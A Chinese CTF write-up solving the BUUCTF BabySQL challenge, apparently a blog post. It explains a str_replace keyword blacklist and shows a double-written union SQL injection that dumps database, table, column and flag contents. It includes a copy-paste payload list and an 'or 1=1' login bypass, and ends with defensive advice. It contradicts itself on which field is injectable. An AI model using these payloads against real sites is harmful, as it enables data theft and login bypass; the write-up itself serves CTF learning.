---
title: "【web】 buuctf-BABYSQL"
date: 2026-12-18 11:19:00
tags:
  - CTF
  - SQL注入
  - 黑名单过滤
categories: buuctf-CTF-web
---

# [极客大挑战 2019]BabySQL Writeup
> 来源：BUU CTF
> 考点：字符型单引号SQL注入、单层 str_replace 黑名单过滤、双写绕过
> 注入点：**username（用户名输入框）**，密码框随意填写，不是注入点

## 题目描述
登录页面，提示网站做了严格关键词过滤。输入单引号会触发 SQL 报错，需要使用双写绕过被过滤关键词，联合查询拿到 flag。

## 原理知识点
### 1. 后端过滤逻辑
伪代码：单层一次性替换，非递归、不是正则整词匹配
```php
$ban = ['union','select','from','where','or','and'];
foreach($ban as $word){
    $username = str_replace($word, '', $username);
}
```

### 2. 双写绕过原理

核心：黑名单关键词嵌入字符串中间；中间的关键词被 `str_replace` 删除，左右两段拼接还原出目标关键词。

表格

| 原始关键词 | 双写构造 | 效果 |
| --- | --- | --- |
| `union` | `ununionion` | 删除中间 `union` → `union` |
| `select` | `seselectlect` | 删除中间 `select` → `select` |
| `from` | `frfromom` | 删除中间 `from` → `from` |
| `where` | `whwhereere` | 删除中间 `where` → `where` |
| `or` | `oorr` | 删除中间 `or` → `or` |

> 
> 限制：如果后端循环多次替换，或者正则完整单词匹配，双写绕过失效。

### 3. 原始 SQL 语句

字符型注入，闭合符号为单引号 `'`

```
select * from user where username='$username' and password='$password'
```

## 解题步骤

> 
> 全部 payload 填写在【用户名】输入框；密码随便填，例如 `1234`。

### ① 确认注入点

用户名输入：

```
1'
```

页面返回 SQL 报错，确认 username 存在注入，单引号闭合。

### ② order by 判断列数

`order`、`by` 需要双写：`oorrder bbyy`
用户名输入：

```
1' oorrder bbyy 3 #
```

页面正常；改成 4 报错，说明一共 3 列。

### ③ 确定回显位置

用户名输入：

```
-1' ununionion seselectlect 1,2,3 #
```

观察页面，第 2、3 列为有效回显位置。

### ④ 爆出当前数据库名

用户名输入：

```
-1' ununionion seselectlect 1,2,database() frfromom infoorrmation_schema.tables whwhereere table_schema=database() #
```

### ⑤ 爆表名

用户名输入：

```
-1' ununionion seselectlect 1,2,group_concat(table_name) frfromom infoorrmation_schema.tables whwhereere table_schema='geek' #
```

得到表：`b4bsql`

### ⑥ 爆字段名

用户名输入：

```
-1' ununionion seselectlect 1,2,group_concat(column_name) frfromom infoorrmation_schema.columns whwhereere table_name='b4bsql' #
```

### ⑦ 查询表内内容，获取 flag

用户名输入：

```
-1' ununionion seselectlect 1,2,group_concat(id,username,passwoorrd) frfromom geek.b4bsql #
```

### 补充：万能密码登录（仅登录）

用户名输入：

```
1' oorr 1=1 #
```

可以直接登录成功，但不一定直接返回 flag，flag 需要 union 查询获取。

## 页面输入 payload 汇总（直接复制粘贴到用户名框）

```
1'
1' oorrder bbyy 3 #
-1' ununionion seselectlect 1,2,3 #
-1' ununionion seselectlect 1,2,database() frfromom infoorrmation_schema.tables whwhereere table_schema=database() #
-1' ununionion seselectlect 1,2,group_concat(table_name) frfromom infoorrmation_schema.tables whwhereere table_schema='geek' #
-1' ununionion seselectlect 1,2,group_concat(column_name) frfromom infoorrmation_schema.columns whwhereere table_name='b4bsql' #
-1' ununionion seselectlect 1,2,group_concat(id,username,passwoorrd) frfromom geek.b4bsql #
1' oorr 1=1 #
```

### 也可以直接利用burpsuite工具post获取响应包也可以，那样的话，响应的内容更加清楚就不会再页面上看不见所有响应包内信息

## 补充知识点

### 万能密码登录（仅登录，拿不到 flag）

双写`oorr`构造永真条件，实现绕过登录：

```
username=admin&password=1' oorr 1=1 %23
```

> 
> 仅可以完成登录，页面不会直接返回 flag，必须使用 union 联合注入查询数据表。
> MySQL 也可以使用`||`逻辑或，不受 or 过滤影响：`password=1' || 1=1 %23`

### 常见踩坑总结

1. `#`注释符号在 URL 中会被截断，**URL 编码为`%23`**；Burp POST raw 数据包直接写`#`即可。
2. 如果空格被过滤，可以使用`/**/`替换所有空格。
3. 部分复现环境库名不是`geek`，以 payload 回显结果为准。
4. `username`参数部分靶场存在异常，优先使用`password`注入。
5. 双写绕过只适用于单层`str_replace`简单删除，遇到循环过滤 / 正则整词匹配，该绕过失效。

## 拓展思考：防御方案

1. 使用预编译语句（PDO 预处理），彻底杜绝 SQL 注入，不要依赖黑名单过滤。
2. 黑名单过滤不要使用简单`str_replace`子串删除；尽量使用正则完整单词匹配。
3. 输入做白名单校验，严格限制输入数据格式。